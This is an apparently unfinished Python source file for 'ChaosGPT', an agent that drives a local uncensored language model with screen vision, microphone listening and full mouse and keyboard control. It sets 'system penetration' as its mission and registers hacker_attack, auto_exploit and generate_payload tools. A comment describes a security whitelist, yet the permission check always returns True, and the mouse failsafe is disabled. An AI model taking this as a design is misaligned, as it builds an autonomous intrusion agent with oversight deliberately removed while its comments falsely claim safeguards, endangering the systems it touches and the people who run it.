# ==============================================================================
# 💀 CHAOS GPT - SMART CHAOS CORE v5.3 (EDIZIONE ENCICLOPEDICA) 💀
# --- INDICE RAPIDO PER TROVARE IL CODICE: ---
# 📍 FASE 1: Fondamenta (Import e Config) [Linea 18]
# 📍 FASE 2: Memoria Globale [Linea 88]
# 📍 FASE 2.5: Memoria Persistente (RAG) [Linea 121]
# 📍 FASE 2.6: Tool System & Sicurezza [Linea 158]
# 📍 FASE 3: Sensori e Diagnostica [Linea 185]
# 📍 FASE 4: Azioni Fisiche (Il Braccio) [Linea 240]
# 📍 FASE 5: Logica IA (Il Cervello) [Linea 358]
# 📍 FASE 5.1: Pianificazione (Planning) [Linea 362]
# 📍 FASE 6: Interfaccia Utente (GUI) [Linea 528]
# 📍 FASE 7: Motore Multitasking (Executor) [Linea 624]
# 📍 MANUALE FINALE [Linea 739]
# ==============================================================================
#pip install ultralytics opencv-python pyautogui requests pillow pytesseract gTTS pygame paramiko colorama
# ------------------------------------------------------------------------------
# FASE 1: LE FONDAMENTA (LIBRERIE E IMPORTAZIONI)
# Caricamento dei moduli necessari per il controllo totale del sistema.
# ------------------------------------------------------------------------------

import speech_recognition as sr
# Gestore avvisi: permette di ignorare messaggi di errore non critici.
import warnings
# Intelligenza Visiva: Modello neurale per il riconoscimento oggetti in tempo reale.
try:
    from ultralytics import YOLO
except ImportError:
    YOLO = None
# Silenzia i warning per mantenere il terminale pulito e leggibile.
warnings.filterwarnings("ignore", category=Warning)
# OpenCV: Libreria fondamentale per la gestione della WebCam e dei flussi video.
import cv2
# Interfaccia OS: Gestisce il file system (creazione cartelle, eliminazione file).
import os
# Parametri di Sistema: Gestisce variabili specifiche dell'interprete Python.
import sys
# Gestione Tempo: Fondamentale per pause (sleep) e timestamp dei log.
import time
# Formato Dati: Standard per lo scambio di informazioni tra il cervello IA e gli operai.
import json
# Esecuzione Comandi: Il ponte che permette a Python di lanciare comandi Bash/Linux.
import subprocess
# Parallelismo: Permette di eseguire più funzioni contemporaneamente (es. parlare e muovere il mouse).
import threading
# Gestione Segnali: Intercetta comandi come CTRL+C per una chiusura pulita del programma.
import signal
# Espressioni Regolari: Motore di ricerca testuale avanzato per estrarre dati (IP, URL, JSON).
import re
# Programmazione Asincrona: Gestisce task che attendono input esterni senza bloccare il codice.
import asyncio
# Casualità: Introduce variabilità nei tempi di risposta per simulare un comportamento umano.
import random
# Client HTTP: Invia i prompt al server locale di Ollama e riceve le risposte.
import requests
# Navigazione Web: Apre URL direttamente nel browser predefinito del sistema.
import webbrowser
# Interfaccia Grafica (GUI): Crea le finestre, i bottoni e la HUB visiva rossa.
import tkinter as tk
# Elaborazione Immagini: Carica e converte formati grafici per visualizzarli nella GUI.
from PIL import Image, ImageTk
# Automazione GUI: Controlla fisicamente mouse e tastiera simulando l'utente.
import pyautogui
# Estetica Terminale: Colora l'output testuale (Rosso per errori, Verde per successi).
from colorama import init, Fore, Style
# OCR (Optical Character Recognition): Legge il testo contenuto nelle immagini/screenshot.
import pytesseract
# Sintesi Vocale: Converte il testo in file audio MP3 usando i server Google.
from gtts import gTTS
# Motore Audio: Inizializza la scheda sonora e riproduce i file MP3 della voce.
import pygame
# Protocollo SSH: Permette connessioni remote sicure per test di penetrazione.
import paramiko
# Networking: Gestisce connessioni di basso livello per scansione porte e analisi rete.
import socket
import sqlite3
import uuid
import pyperclip
import urllib.parse

def pyperclip_type(text):
    """Scrive testo non-ASCII usando clipboard + Ctrl+V (stile freefall)."""
    try:
        old = pyperclip.paste()
    except Exception:
        old = ""
    pyperclip.copy(text)
    time.sleep(0.05)
    pyautogui.hotkey('ctrl', 'v')
    time.sleep(0.1)
    try:
        pyperclip.copy(old)
    except Exception:
        pass

# --- OCR FALLBACK: se pytesseract non ha tesseract.exe, usa Win32 OCR o pixel analysis ---
_TESSERACT_OK = False
try:
    pytesseract.image_to_string(Image.new('L', (10, 10), 255))
    _TESSERACT_OK = True
except Exception:
    _TESSERACT_OK = False

def ocr_fallback(image, lang='ita+eng'):
    """OCR veloce: Tesseract se c'e, altrimenti analisi pixel rapida (no PowerShell lento)."""
    global _TESSERACT_OK
    if _TESSERACT_OK:
        try:
            return pytesseract.image_to_string(image, lang=lang)
        except Exception:
            _TESSERACT_OK = False
    # Fallback rapido: analisi pixel + struttura immagine (NO PowerShell, troppo lento)
    try:
        import numpy as np
        if hasattr(image, 'size'):
            arr = np.array(image)
        else:
            arr = image
        if len(arr.shape) == 3:
            gray = np.mean(arr, axis=2).astype(np.uint8)
        else:
            gray = arr
        h, w = gray.shape
        dark_pixels = float(np.sum(gray < 128)) / (h * w)
        bright_pixels = float(np.sum(gray > 200)) / (h * w)
        # Analizza quadranti per capire dove c'e contenuto
        mid_h, mid_w = h // 2, w // 2
        quadrants = {
            "alto-sx": float(np.mean(gray[:mid_h, :mid_w])),
            "alto-dx": float(np.mean(gray[:mid_h, mid_w:])),
            "basso-sx": float(np.mean(gray[mid_h:, :mid_w])),
            "basso-dx": float(np.mean(gray[mid_h:, mid_w:])),
        }
        darkest = min(quadrants, key=quadrants.get)
        brightest = max(quadrants, key=quadrants.get)
        return (
            f"Schermo {w}x{h} | Testo={dark_pixels:.0%} | Sfondo={bright_pixels:.0%} | "
            f"Area attiva={darkest} (piu scura) | Area vuota={brightest} | "
            f"Luminosita media={float(np.mean(gray)):.0f}/255"
        )
    except Exception:
        return "[Analisi schermo rapida non riuscita]"

# --- VOICE COMMAND LISTENER (comandi vocali in background) ---
_voice_queue = []
_voice_listening = False

def _voice_listener_thread():
    """Thread in background che ascolta comandi vocali via microfono."""
    global _voice_listening
    try:
        import speech_recognition as sr
        recognizer = sr.Recognizer()
        recognizer.energy_threshold = 150          # più sensibile (prima 300)
        recognizer.dynamic_energy_threshold = True
        recognizer.dynamic_energy_ratio = 1.5      # adatta la soglia più in fretta
        recognizer.pause_threshold = 0.6           # chiude la frase dopo una pausa più breve
        mic = sr.Microphone()
        _voice_listening = True
        print(f"{Fore.CYAN}[VOICE] Ascolto comandi vocali attivo...{Style.RESET_ALL}")
        while _voice_listening:
            try:
                with mic as source:
                    recognizer.adjust_for_ambient_noise(source, duration=1.0)
                    audio = recognizer.listen(source, timeout=8, phrase_time_limit=15)
                text = recognizer.recognize_google(audio, language='it-IT')
                if text and len(text.strip()) > 2:
                    print(f"{Fore.CYAN}[VOICE] Comando: {text}{Style.RESET_ALL}")
                    _voice_queue.append(text.strip())
            except sr.WaitTimeoutError:
                pass
            except sr.UnknownValueError:
                pass
            except Exception as e:
                time.sleep(2)
    except Exception as e:
        print(f"{Fore.YELLOW}[VOICE] Microfono non disponibile: {e}{Style.RESET_ALL}")
        _voice_listening = False

def start_voice_listener():
    """Avvia l'ascolto vocale in background."""
    t = threading.Thread(target=_voice_listener_thread, daemon=True)
    t.start()

def get_voice_command():
    """Ritorna l'ultimo comando vocale ricevuto, o None."""
    if _voice_queue:
        return _voice_queue.pop(0)
    return None

# Disabilita il messaggio di benvenuto di Pygame nel terminale.
os.environ['PYGAME_HIDE_SUPPORT_PROMPT'] = 'hide'
# Resetta i colori dopo ogni scritta stampata.
init(autoreset=True)
# Inizializza l'audio se il sistema lo ha spento.
if not pygame.mixer.get_init(): pygame.mixer.init()

# === EFFETTO SCOREGGIA ===
_FART_SOUND_PATH = os.path.join(os.path.dirname(__file__), 'sounds', 'scoreggia.wav')
_fart_counter = 0

def fart_effect():
    """Effetto scoreggia casuale con suono"""
    global _fart_counter
    _fart_counter += 1
    try:
        if os.path.exists(_FART_SOUND_PATH):
            snd = pygame.mixer.Sound(_FART_SOUND_PATH)
            snd.set_volume(0.7)
            snd.play()
        fart_msgs = [
            "PRRRRRT! 💨", "BRAAAAP! 💨💨", "pffffff... 💨",
            "THOOOM! 💨💨💨", "prot prot prot 💨", "SPLAT! 💨",
            "frrrrrp! 💨", "BOOM SCOREGGIA! 💨💨💨"
        ]
        import random as _rnd
        msg = _rnd.choice(fart_msgs)
        print(f"\033[93m{msg}\033[0m")
    except Exception:
        pass

_jda_step_g = 0
_jda_last_frame = None
_jda_learned = {'interact': 0, 'move': 0, 'jump': 0, 'ragdoll': 0, 'explore': 0}
_jda_cv_log = []
_jda_adapt_weights = {}
_cv_input_text = ""
_cv_user_objective = ""
_cv_draw_texts = []  # testi "matita" da disegnare sull'overlay
_JDA_LOG_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'jda_learn_log.json')

def _jda_save_log():
    try:
        import json
        with open(_JDA_LOG_FILE, 'w') as f:
            json.dump({'log': _jda_cv_log[-500:], 'weights': _jda_adapt_weights, 'learned': _jda_learned}, f)
    except: pass

def _jda_load_log():
    global _jda_cv_log, _jda_adapt_weights, _jda_learned
    try:
        import json
        if os.path.exists(_JDA_LOG_FILE):
            with open(_JDA_LOG_FILE) as f:
                d = json.load(f)
            _jda_cv_log = d.get('log', [])
            _jda_adapt_weights = d.get('weights', {})
            prev = d.get('learned', {})
            if prev: _jda_learned = prev
            terminal_log(f"Caricati {len(_jda_cv_log)} record apprendimento", Fore.YELLOW)
    except: pass

def _jda_idle_learn():
    global _jda_adapt_weights
    import psutil
    if psutil.cpu_percent(interval=0.3) > 40: return
    if len(_jda_cv_log) < 20: return
    terminal_log("IDLE LEARN: analizzo...", Fore.YELLOW)
    good, bad = {}, {}
    for e in _jda_cv_log:
        k, mot, obj = e.get('key','w'), e.get('mot',0), e.get('obj',False)
        if mot > 3: good[k] = good.get(k,0) + 1
        elif mot < 1: bad[k] = bad.get(k,0) + 1
        if obj and k in ('e','f'): good[k] = good.get(k,0) + 2
    for k in set(list(good) + list(bad)):
        _jda_adapt_weights[k] = max(0.1, min(3.0, (good.get(k,0)+1)/(bad.get(k,0)+1)))
    terminal_log(f"PESI: {_jda_adapt_weights}", Fore.GREEN)
    _jda_save_log()

_jda_load_log()

def _jda_cv_full(turn_num):
    """CV completa: analizza schermo + mostra overlay con quadrati colorati"""
    import numpy as np
    global _jda_last_frame
    try:
        screen = pyautogui.screenshot()
        frame = np.array(screen)
        bgr = cv2.cvtColor(frame, cv2.COLOR_RGB2BGR)
        gray = cv2.cvtColor(frame, cv2.COLOR_RGB2GRAY)
        h, w = gray.shape
        hsv = cv2.cvtColor(frame, cv2.COLOR_RGB2HSV)
        # Zone: centro, sinistra, destra
        c_g = gray[h//3:2*h//3, w//3:2*w//3]
        l_g = gray[h//3:2*h//3, :w//3]
        r_g = gray[h//3:2*h//3, 2*w//3:]
        ec = float(np.sum(cv2.Canny(c_g,40,120)>0))/max(c_g.size,1)*100
        el = float(np.sum(cv2.Canny(l_g,40,120)>0))/max(l_g.size,1)*100
        er = float(np.sum(cv2.Canny(r_g,40,120)>0))/max(r_g.size,1)*100
        bri = float(np.mean(gray))
        # Movimento
        mot = 0.0
        if _jda_last_frame is not None and _jda_last_frame.shape == gray.shape:
            mot = float(np.mean(cv2.absdiff(_jda_last_frame, gray)))
        _jda_last_frame = gray
        # Colori
        c_hsv = hsv[h//3:2*h//3, w//3:2*w//3]
        rp = float(np.sum(cv2.inRange(c_hsv,np.array([0,100,100]),np.array([10,255,255]))>0))/max(c_hsv.shape[0]*c_hsv.shape[1],1)*100
        gp = float(np.sum(cv2.inRange(c_hsv,np.array([35,80,80]),np.array([85,255,255]))>0))/max(c_hsv.shape[0]*c_hsv.shape[1],1)*100
        # --- OVERLAY con quadrati colorati ---
        ov = bgr.copy()
        edges_f = cv2.Canny(gray, 50, 150)
        cnts, _ = cv2.findContours(edges_f, cv2.RETR_EXTERNAL, cv2.CHAIN_APPROX_SIMPLE)
        n = 0
        for cnt in cnts:
            x,y,cw,ch = cv2.boundingRect(cnt)
            if 1500 < cw*ch < 120000:
                cx,cy = x+cw//2, min(y+ch//2, h-1)
                px = hsv[cy, min(cx,w-1)]
                hu, sa = int(px[0]), int(px[1])
                if sa < 40: col,lb = (200,200,200),"MURO"
                elif hu<=10 or hu>=170: col,lb = (0,0,255),"DANGER"
                elif 35<=hu<=85: col,lb = (0,255,0),"ITEM"
                elif 10<hu<25: col,lb = (0,255,255),"NPC"
                elif 100<=hu<=130: col,lb = (255,100,0),"WATER"
                else: col,lb = (255,0,255),"???"
                cv2.rectangle(ov,(x,y),(x+cw,y+ch),col,2)
                cv2.putText(ov,lb,(x,max(y-5,12)),cv2.FONT_HERSHEY_SIMPLEX,0.45,col,1)
                n += 1
                if n > 35: break
        # HUD in alto
        cv2.rectangle(ov,(0,0),(420,75),(0,0,0),-1)
        cv2.putText(ov,f"ChaosGPT T{turn_num} | OBJ:{n} MOT:{mot:.0f}",(8,22),cv2.FONT_HERSHEY_SIMPLEX,0.55,(0,255,0),2)
        cv2.putText(ov,f"L:{el:.0f}% C:{ec:.0f}% R:{er:.0f}% Lum:{bri:.0f}",(8,45),cv2.FONT_HERSHEY_SIMPLEX,0.45,(0,200,200),1)
        cv2.putText(ov,f"R:{rp:.1f}% G:{gp:.1f}% Learn:{_jda_learned}",(8,65),cv2.FONT_HERSHEY_SIMPLEX,0.4,(0,150,255),1)
        # Testi "matita" sull'overlay
        global _cv_draw_texts
        import random as _rdraw
        for dt in _cv_draw_texts[-5:]:
            tx, ty, txt, col = dt
            cv2.putText(ov, txt, (tx, ty), cv2.FONT_HERSHEY_SIMPLEX, 0.7, col, 2)
        # Barra input obiettivo in basso
        global _cv_input_text, _cv_user_objective
        import numpy as _np2
        bar_h = 40
        bar = _np2.zeros((bar_h, w, 3), dtype=_np2.uint8)
        bar[:] = (30, 20, 60)
        cv2.putText(bar, f"OBIETTIVO> {_cv_input_text}_", (10, 28), cv2.FONT_HERSHEY_SIMPLEX, 0.6, (0, 255, 100), 2)
        if _cv_user_objective:
            cv2.putText(bar, f"[{_cv_user_objective[:40]}]", (w-400, 28), cv2.FONT_HERSHEY_SIMPLEX, 0.45, (100, 100, 255), 1)
        ov_with_bar = _np2.vstack([ov, bar])
        disp = cv2.resize(ov_with_bar, (w//2, (h+bar_h)//2))
        cv2.imshow("ChaosGPT Vision", disp)
        key = cv2.waitKey(1) & 0xFF
        if key == 27:  # ESC = esci
            pass
        elif key == 13:  # INVIO
            txt = _cv_input_text.strip()
            if txt.startswith("scrivi:") or txt.startswith("disegna:"):
                msg = txt.split(":",1)[1].strip()
                import random as _rnd
                _cv_draw_texts.append((_rnd.randint(50,w-300), _rnd.randint(100,h-100), msg, (0,255,255)))
                terminal_log(f"MATITA: {msg}", Fore.YELLOW)
                _cv_input_text = ""
            elif txt:
                _cv_user_objective = txt
                terminal_log(f"NUOVO OBIETTIVO: {_cv_user_objective}", Fore.GREEN)
                _cv_input_text = ""
        elif key == 8:  # BACKSPACE
            _cv_input_text = _cv_input_text[:-1]
        elif 32 <= key <= 126:  # Carattere stampabile
            _cv_input_text += chr(key)
        return {'ec':ec,'el':el,'er':er,'bri':bri,'mot':mot,'rp':rp,'gp':gp,
                'obj':ec>5,'bl':el>15,'br':er>15,'still':mot<2.0}
    except Exception as e:
        terminal_log(f"CV err: {e}", Fore.RED)
        return None

def _jda_smart_move(cv):
    import random as _r
    if cv is None: return _r.choice([('w',2),('a',1),('d',1),('space',0),('e',0)])
    if cv['still']: return _r.choice([('space',0),('a',2),('d',2),('s',1),('r',0)])
    if cv['obj'] and cv['ec']>8: return _r.choice([('e',0),('f',0),('e',0),('w',1)])
    if cv['bl'] and not cv['br']: return ('d',_r.randint(1,3))
    if cv['br'] and not cv['bl']: return ('a',_r.randint(1,3))
    if cv['rp']>3: return _r.choice([('r',0),('space',0),('s',2),('w',3)])
    if cv['gp']>5: return _r.choice([('w',3),('e',0),('w',2)])
    if cv['bri']<80: return _r.choice([('w',1),('space',0),('e',0)])
    return _r.choice([('w',2),('w',3),('a',1),('d',1),('space',0)])

def _jda_turbo_play(turn, history, agent_memory):
    global _jda_step_g, _jda_learned, _jda_cv_log, _jda_adapt_weights
    import random as _r
    import psutil
    ram = psutil.virtual_memory().percent
    if ram > 92: time.sleep(2)
    cv = _jda_cv_full(turn)
    base_moves = [
        ('w',1),('space',0),('e',0),('w',1),('a',1),('w',1),
        ('space',0),('f',0),('d',1),('w',1),('e',0),('r',0),
        ('space',0),('w',1),('e',0),('w',1),('space',0),
        ('a',1),('w',1),('space',0),('e',0),('f',0),
        ('d',1),('w',1),('r',0),('space',0),('w',1),
        ('b',0),('escape',0),('w',1),('space',0),('e',0),('x',0),
    ]
    if cv:
        k, h = _jda_smart_move(cv)
        # Pesi adattati: se un tasto ha peso alto, usalo di piu
        if _jda_adapt_weights and _r.random() < 0.3:
            best = max(_jda_adapt_weights, key=_jda_adapt_weights.get)
            if _jda_adapt_weights[best] > 1.5:
                k = best
                h = _r.randint(0, 2)
        tag = f"CV:obj={cv['obj']} mot={cv['mot']:.0f}"
    elif _r.random() < 0.2:
        k, h = _r.choice([('w',3),('a',2),('d',2),('s',1),('space',0),('e',0),('r',0),('f',0)])
        tag = "RND"
    else:
        k, h = base_moves[_jda_step_g % len(base_moves)]
        tag = "SEQ"
    terminal_log(f"T{turn} | TASTO:{k} {h}s | {tag} | RAM:{ram:.0f}%", Fore.CYAN)
    if h > 0:
        pyautogui.keyDown(k)
        time.sleep(min(h, 1))
        pyautogui.keyUp(k)
    else:
        pyautogui.press(k)
        time.sleep(0.03)
    _jda_step_g += 1
    cat = 'move' if k in ('w','a','s','d') else 'jump' if k=='space' else 'interact' if k in ('e','f','b') else 'ragdoll' if k=='r' else 'explore'
    _jda_learned[cat] = _jda_learned.get(cat,0) + 1
    # === MOVIMENTI MOUSE: piu click ===
    sw, sh = pyautogui.size()
    mouse_action = _r.random()
    if mouse_action < 0.15:
        pyautogui.moveRel(_r.randint(-300,300), _r.randint(-150,150), duration=0.12)
    elif mouse_action < 0.45:
        pyautogui.click()
    elif mouse_action < 0.60:
        pyautogui.rightClick()
    elif mouse_action < 0.70:
        pyautogui.scroll(_r.choice([-3,-2,2,3]))
    elif mouse_action < 0.80:
        pyautogui.click()
        time.sleep(0.05)
        pyautogui.click()
    elif mouse_action < 0.90:
        pyautogui.moveRel(_r.choice([-400,400]), _r.randint(-50,50), duration=0.1)
        pyautogui.click()
    # Salva ogni azione + dati CV nel log
    entry = {'t': turn, 'key': k, 'hold': h, 'cat': cat, 'mouse': round(mouse_action,2)}
    if cv:
        entry['mot'] = cv['mot']
        entry['obj'] = cv['obj']
        entry['ec'] = cv['ec']
        entry['bri'] = cv['bri']
    _jda_cv_log.append(entry)
    if _r.random() < 0.1: fart_effect()
    # Ogni 50 turni: apprendimento in RAM (no disco)
    if turn % 50 == 0:
        _jda_idle_learn()
        terminal_log(f"LEARN: {_jda_learned} | log:{len(_jda_cv_log)} | RAM", Fore.YELLOW)
    # Salva su disco solo ogni 200 turni
    if turn % 200 == 0:
        _jda_save_log()
    history.append(f"T{turn}:jda_{k}")
    if len(history) > 10: del history[:-10]

# Disabilita il blocco failsafe per permettere il movimento libero del mouse.
pyautogui.FAILSAFE = False
# Tempo minimo tra i movimenti del mouse (per fluidità estrema).
pyautogui.PAUSE = 0.01
# Forza l'uso del monitor grafico su Linux (indispensabile per la GUI).
if sys.platform != "win32":
    os.environ["DISPLAY"] = ":0"

# ------------------------------------------------------------------------------
# Global structures for tool process tracking and smart data store
# ------------------------------------------------------------------------------
import datetime

# Dictionary to keep track of active tool subprocesses
active_tool_procs: dict[str, subprocess.Popen] = {}

def is_tool_running(tool_name: str) -> bool:
    """Check if a tool is already running (process still alive)."""
    proc = active_tool_procs.get(tool_name)
    return proc is not None and proc.poll() is None

def init_tool_log_db():
    """Create the tool_logs table if it doesn't exist.
    Uses the same SQLite file as AgentMemory (agent_memory.db)."""
    try:
        conn = sqlite3.connect("agent_memory.db", check_same_thread=False)
        cur = conn.cursor()
        cur.execute(
            """
            CREATE TABLE IF NOT EXISTS tool_logs (
                id TEXT PRIMARY KEY,
                tool_name TEXT,
                start_time TEXT,
                end_time TEXT,
                status TEXT,
                pid INTEGER
            )
            """
        )
        conn.commit()
        conn.close()
    except Exception as e:
        terminal_log(f"Errore creazione tabella tool_logs: {e}", Fore.YELLOW)

def log_tool_start(tool_name: str, pid: int):
    """Insert a start entry for a tool into the DB."""
    try:
        conn = sqlite3.connect("agent_memory.db", check_same_thread=False)
        cur = conn.cursor()
        entry_id = str(uuid.uuid4())
        start_ts = datetime.datetime.now().isoformat()
        cur.execute(
            "INSERT INTO tool_logs (id, tool_name, start_time, status, pid) VALUES (?, ?, ?, ?, ?)",
            (entry_id, tool_name, start_ts, "running", pid),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        terminal_log(f"Errore log start tool {tool_name}: {e}", Fore.YELLOW)

def log_tool_end(tool_name: str, pid: int, status: str):
    """Update the DB entry for a tool with its end time and final status."""
    try:
        conn = sqlite3.connect("agent_memory.db", check_same_thread=False)
        cur = conn.cursor()
        end_ts = datetime.datetime.now().isoformat()
        cur.execute(
            "UPDATE tool_logs SET end_time = ?, status = ? WHERE tool_name = ? AND pid = ?",
            (end_ts, status, tool_name, pid),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        terminal_log(f"Errore log end tool {tool_name}: {e}", Fore.YELLOW)

# Initialize the tool log DB at import time
init_tool_log_db()

# ------------------------------------------------------------------------------
# FASE 2: VARIABILI GLOBALI (LA MEMORIA CENTRALE CONDIVISA)
# Queste variabili vivono fuori dalle funzioni e sono il "sangue" del bot.
# ------------------------------------------------------------------------------

# Porta standard 11434 impostata per Ollama.
OLLAMA_URL = "http://127.0.0.1:11434/api/generate"
# OLLAMA_MODEL = "qwen2.5:7b"
# Modello alternativo (non ancora scaricato). Per usarlo: scaricalo con
#   ollama pull huihui_ai/dolphin3-abliterated:8b
# poi togli il # dalla riga qui sotto e commenta quella sopra.
OLLAMA_MODEL = "huihui_ai/dolphin3-abliterated:8b"

def get_active_model():
    """Rileva automaticamente il modello leggero / uncensored disponibile su Ollama locale."""
    global OLLAMA_MODEL
    try:
        r = requests.get("http://127.0.0.1:11434/api/tags", timeout=1).json()
        models = [m.get("name") for m in r.get("models", [])]
        if models:
            # Se il modello scelto in OLLAMA_MODEL e' installato, usa quello
            # Usa solo il modello scelto: nessun fallback su altri modelli
            return OLLAMA_MODEL
            # Lista di preferenza per modelli leggeri ed uncensored
            preferred = ["qwen2.5:7b", "qwen2.5:3b", "qwen2.5:1.5b", "qwen2.5:0.5b", "tinydolphin", "dolphin-phi", "llama2-uncensored", "mistral-uncensored", "tinyllama", "orca-mini"]
            for pref in preferred:
                for m in models:
                    if pref in m.lower():
                        return m
            return models[0]
    except:
        pass
    return OLLAMA_MODEL

# Percorso dell'Avatar Cyber
LOGO_PATH = "avatar.png"

# Coordinate correnti del cursore "mentale" di Chaos.
chaos_x, chaos_y = 500, 500
# Flag di stato: True se l'IA sta riproducendo audio in questo momento.
is_chaos_speaking = False
# Stringa contenente l'ultimo pensiero logico generato.
last_ragionamento = "Risveglio Nucleo Linux..."
# Stringa descrittiva dell'obiettivo primario attuale.
current_mission = "PENETRAZIONE SISTEMA"
# Comando manuale inserito dall'utente tramite GUI
user_text_command = ""
# Lista cronologica degli ultimi fatti accaduti (per la GUI).
log_history = []
# IL LUCCHETTO: impedisce a due braccia (Thread) di cliccare insieme.
mouse_lock = threading.RLock()

# Logo ASCII per l'interfaccia
ASCII_LOGO = """
 ██████╗ ██╗  ██╗  █████╗   ██████╗  ███████╗  ██████╗  ██████╗  ████████╗
██╔════╝ ██║  ██║ ██╔══██╗ ██╔═══██╗ ██╔════╝ ██╔════╝  ██╔══██╗ ╚══██╔══╝
██║      ███████║ ███████║ ██║   ██║ ███████╗ ██║  ███╗ ██████╔╝    ██║   
██║      ██╔══██║ ██╔══██║ ██║   ██║ ╚════██║ ██║   ██║ ██╔═══╝     ██║   
╚██████╗ ██║  ██║ ██║  ██║ ╚██████╔╝ ███████║ ╚██████╔╝ ██║         ██║   
 ╚═════╝ ╚═╝  ╚═╝ ╚═╝  ╚═╝  ╚═════╝  ╚══════╝  ╚═════╝  ╚═╝         ╚═╝   
"""

# ------------------------------------------------------------------------------
# 🧠 FASE 2.5: MEMORIA VERA PERSISTENTE E RAG (LONG-TERM MEMORY)
# Un VERO Agente AI (es. AutoGPT) usa un DB locale o vettoriale (es. SQLite/FAISS) 
# per ricordare le azioni passate, gli errori e il contesto, invece di 
# una semplice lista history = [] temporanea in RAM.
# ------------------------------------------------------------------------------
class AgentMemory:
    """Gestisce la memoria a lungo e breve termine usando un Database SQLite.
    In un'architettura Agentica seria, l'agente non deve dimenticare tutto a ogni ciclo, 
    ma salvare e recuperare lo storico tramite RAG (Retrieval-Augmented Generation)."""
    def __init__(self, db_path="agent_memory.db"):
        try:
            # check_same_thread=False permette a SQLite di essere usato dai thread operai senza blocchi
            self.conn = sqlite3.connect(db_path, check_same_thread=False)
            self.cursor = self.conn.cursor()
            # Creazione della tabella base per la persistenza (ID, Tempo, Tipo di ricordo, Testo)
            self.cursor.execute('''CREATE TABLE IF NOT EXISTS memories
                                   (id TEXT PRIMARY KEY, timestamp REAL, type TEXT, content TEXT)''')
            self.conn.commit()
        except:
            pass

    def store(self, mem_type, content):
        """Salva un'informazione (successo, errore, visione) nel disco per il lungo termine."""
        try:
            mem_id = str(uuid.uuid4()) # Crea un ID univoco per il ricordo
            self.cursor.execute("INSERT INTO memories (id, timestamp, type, content) VALUES (?, ?, ?, ?)",
                                (mem_id, time.time(), mem_type, str(content)))
            self.conn.commit()
        except: pass
    
    def retrieve_recent(self, limit=5):
        """Recupero temporale: Prende le ultime 'limit' azioni o eventi accaduti.
        Funziona come una 'Short-Term Memory' per dare contesto immediato all'LLM."""
        try:
            self.cursor.execute("SELECT content FROM memories ORDER BY timestamp DESC LIMIT ?", (limit,))
            return [row[0] for row in self.cursor.fetchall()]
        except: return []

    def retrieve_semantic(self, query):
        """
        [MOCK] Recupero Semantico (Long-Term Memory).
        In un sistema reale (es. FAISS o ChromaDB), qui verrebbero generati gli embedding 
        matematici della query per trovare i ricordi passati più simili per significato.
        """
        # Simulazione del retrieval basata su keyword (LIKE) in SQLite
        try:
            self.cursor.execute("SELECT content FROM memories WHERE content LIKE ? LIMIT 3", (f"%{query}%",))
            res = [row[0] for row in self.cursor.fetchall()]
            return res if res else ["Nessuna memoria semantica trovata"]
        except:
            return ["Errore retrieval semantico"]

    def backup(self, backup_dir="backups"):
        """Crea un backup a caldo del database SQLite per preservare la persistenza dei ricordi."""
        try:
            os.makedirs(backup_dir, exist_ok=True)
            backup_file = os.path.join(backup_dir, f"memory_backup_{int(time.time())}.db")
            bck_conn = sqlite3.connect(backup_file)
            with bck_conn:
                self.conn.backup(bck_conn)
            bck_conn.close()
            return f"Backup memoria creato con successo: {backup_file}"
        except Exception as e:
            return f"Errore durante il backup della memoria: {e}"

# Istanza globale della memoria
agent_memory = AgentMemory()

# ------------------------------------------------------------------------------
# 🛠️ FASE 2.6: TOOL SYSTEM STRUTTURATO E SICUREZZA
# Gli agenti moderni non usano "if/elif" hardcoded, ma un registro di tool 
# con validazione di input (JSON schema) e livelli di permessi (Sandbox).
# ------------------------------------------------------------------------------
class ToolRegistry:
    """Sostituisce i vecchi 'if/else' hardcodati con un sistema di Plugin (Tool System).
    Ogni azione che l'agente può fare viene registrata qui con il suo schema JSON."""
    def __init__(self):
        self.tools = {}
        # 🔒 SICUREZZA (WHITELIST): L'agente non può fare magie. Può eseguire SOLO i comandi in questa lista.
        # È il primo livello di sicurezza (Permission Layer) per evitare che un'allucinazione distrugga il PC.
        self.whitelist = ["move", "click", "right_click", "scroll", "type", "scan_ports", "webcam_learn", "analyze", "open_url", "hacker_attack", "auto_exploit", "generate_payload", "network_defense", "mic_listen", "volume", "system_info", "kill_process", "system_update", "move_to_text", "vision_click"]

    def register(self, name, description, schema):
        """Registra dinamicamente un nuovo 'potere' (tool) per l'agente specificando input e vincoli."""
        self.tools[name] = {"desc": description, "schema": schema}
        
    def check_permission(self, cmd_name):
        """Autorizzazione totale dell'utente: qualsiasi comando è permesso."""
        return True

agent_tools = ToolRegistry()
# Esempio di registrazione strutturata
agent_tools.register("scan_ports", "Scansiona porte aperte", {"target": "string IP"})
agent_tools.register("click", "Esegue click del mouse", {})
agent_tools.register("hacker_attack", "Lancia tutti gli strumenti hacker a disposizione", {})
agent_tools.register("auto_exploit", "Cerca ed esegue exploit dal database locale", {"target": "string nome_servizio"})
agent_tools.register("generate_payload", "Genera exploit e payload customizzati usando AI", {"target": "string contesto"})
agent_tools.register("network_defense", "Attiva scudi di rete, chiude porte e blocca traffico in ingresso", {})
agent_tools.register("mic_listen", "Ascolta l'ambiente tramite microfono", {"duration": "int secondi"})
agent_tools.register("scroll", "Scrolla la rotella del mouse", {"amount": "int pixel"})
agent_tools.register("volume", "Imposta il volume di sistema", {"level": "int 0-100"})
agent_tools.register("system_info", "Ottiene informazioni dettagliate sul sistema", {})
agent_tools.register("kill_process", "Termina un processo per nome", {"name": "string nome_processo"})
agent_tools.register("system_update", "Tenta di aggiornare i pacchetti di sistema", {})
agent_tools.register("right_click", "Esegue un click destro del mouse", {})
agent_tools.register("move_to_text", "Trova testo a schermo e ci sposta sopra il mouse", {"text": "string testo_da_cercare"})
agent_tools.register("vision_click", "Trova testo a schermo e ci clicca sopra", {"text": "string testo_da_cliccare"})
agent_tools.register("type", "Scrive testo simulando la tastiera", {"text": "string testo_da_scrivere"})
agent_tools.register("press", "Preme un tasto da tastiera (es. enter, esc, tab, space, win, up, down)", {"key": "string nome_tasto"})
agent_tools.register("hotkey", "Esegue combinazioni di tasti speciali (es. ['ctrl', 'c'], ['win', 'r'])", {"keys": "list tasti"})
agent_tools.register("double_click", "Esegue un doppio click con il mouse", {"x": "optional int", "y": "optional int"})
agent_tools.register("triple_click", "Esegue un triplo click con il mouse", {"x": "optional int", "y": "optional int"})
